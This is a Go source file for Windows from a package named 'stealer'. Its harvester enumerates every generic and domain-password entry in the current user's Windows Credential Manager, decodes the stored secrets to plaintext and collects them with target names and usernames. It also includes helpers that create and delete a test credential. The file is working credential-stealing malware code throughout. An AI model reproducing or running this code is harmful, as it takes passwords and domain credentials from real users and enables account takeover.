//go:build windows

package stealer

import (
	"context"
	"encoding/hex"
	"fmt"
	"strings"
	"unicode/utf16"
	"unsafe"

	"golang.org/x/sys/windows"
)

var (
	advapi32           = windows.NewLazySystemDLL("advapi32.dll")
	procCredEnumerateW = advapi32.NewProc("CredEnumerateW")
	procCredFree       = advapi32.NewProc("CredFree")
	procCredWriteW     = advapi32.NewProc("CredWriteW")
	procCredDeleteW    = advapi32.NewProc("CredDeleteW")
)

type credFiletime struct {
	LowDateTime  uint32
	HighDateTime uint32
}

// credentialW mirrors Win32 CREDENTIALW (x64 layout: 72 bytes). Pointer-sized
// fields use uintptr for Attributes to keep the same size on amd64/arm64.
type credentialW struct {
	Flags              uint32
	Type               uint32
	TargetName         *uint16
	Comment            *uint16
	LastWritten        credFiletime
	CredentialBlobSize uint32
	CredentialBlob     *byte
	Persist            uint32
	AttributeCount     uint32
	Attributes         uintptr
	TargetAlias        *uint16
	UserName           *uint16
}

const (
	credTypeGeneric         = 1
	credTypeDomainPassword  = 2
	credPersistSession      = 1
	credPersistLocalMachine = 2
)

func utf16Ptr(s string) *uint16 {
	p, err := windows.UTF16PtrFromString(s)
	if err != nil {
		return nil
	}
	return p
}

func decodeCredentialBlob(blob []byte) string {
	if len(blob) == 0 {
		return ""
	}
	if len(blob)%2 == 0 {
		u := make([]uint16, len(blob)/2)
		for i := range u {
			u[i] = uint16(blob[2*i]) | uint16(blob[2*i+1])<<8
		}
		printable := true
		for _, r := range u {
			if r == 0 {
				continue
			}
			if r < 0x20 && r != '\t' && r != '\n' && r != '\r' {
				printable = false
				break
			}
		}
		if printable {
			s := strings.TrimRight(string(utf16.Decode(u)), "\x00")
			if s != "" {
				return s
			}
		}
	}
	return hex.EncodeToString(blob)
}

// goCredentialManager enumerates every credential in the current user's
// Windows Credential Manager (generic + domain-visible password entries).
// CREDENTIALW.CredentialBlob is already decrypted for the owning user.
func goCredentialManager() []Finding {
	var count uint32
	var creds uintptr
	r, _, _ := procCredEnumerateW.Call(0, 0, uintptr(unsafe.Pointer(&count)), uintptr(unsafe.Pointer(&creds)))
	if r == 0 || count == 0 || creds == 0 {
		return nil
	}
	defer procCredFree.Call(creds)
	ptrSize := unsafe.Sizeof(uintptr(0))
	var out []Finding
	for i := uint32(0); i < count; i++ {
		p := *(*uintptr)(unsafe.Pointer(creds + uintptr(i)*ptrSize))
		if p == 0 {
			continue
		}
		c := (*credentialW)(unsafe.Pointer(p))
		if c.Type != credTypeGeneric && c.Type != credTypeDomainPassword {
			continue
		}
		target := windows.UTF16PtrToString(c.TargetName)
		user := windows.UTF16PtrToString(c.UserName)
		comment := windows.UTF16PtrToString(c.Comment)
		secret := ""
		if c.CredentialBlob != nil && c.CredentialBlobSize > 0 {
			size := c.CredentialBlobSize
			if size > 64<<10 {
				size = 64 << 10
			}
			raw := make([]byte, size)
			copy(raw, unsafe.Slice(c.CredentialBlob, size))
			secret = decodeCredentialBlob(raw)
		}
		kind := "generic"
		if c.Type == credTypeDomainPassword {
			kind = "domain_password"
		}
		persist := "session"
		switch c.Persist {
		case credPersistLocalMachine:
			persist = "local_machine"
		case 3:
			persist = "enterprise"
		}
		note := fmt.Sprintf("type=%s persist=%s", kind, persist)
		if comment != "" {
			note += " comment=" + comment
		}
		out = append(out, Finding{
			Category: "windows_credential", Source: "Windows Credential Manager",
			Name: target, Username: user, Secret: secret, Note: note,
		})
	}
	return out
}

func (h *harvester) harvestWindowsCredentials(ctx context.Context) {
	if ctx.Err() != nil {
		return
	}
	for _, f := range goCredentialManager() {
		h.add(f)
	}
}

// credWriteForTest / credDeleteForTest let the unit test create and remove a
// throwaway generic credential for the current user.
func credWriteForTest(target, username string, blob []byte) error {
	c := credentialW{
		Type:               credTypeGeneric,
		TargetName:         utf16Ptr(target),
		UserName:           utf16Ptr(username),
		CredentialBlobSize: uint32(len(blob)),
		Persist:            credPersistLocalMachine,
	}
	if len(blob) > 0 {
		c.CredentialBlob = &blob[0]
	}
	r, _, err := procCredWriteW.Call(uintptr(unsafe.Pointer(&c)), 0)
	if r == 0 {
		return fmt.Errorf("CredWriteW: %w", err)
	}
	return nil
}

func credDeleteForTest(target string) {
	procCredDeleteW.Call(uintptr(unsafe.Pointer(utf16Ptr(target))), credTypeGeneric, 0)
}
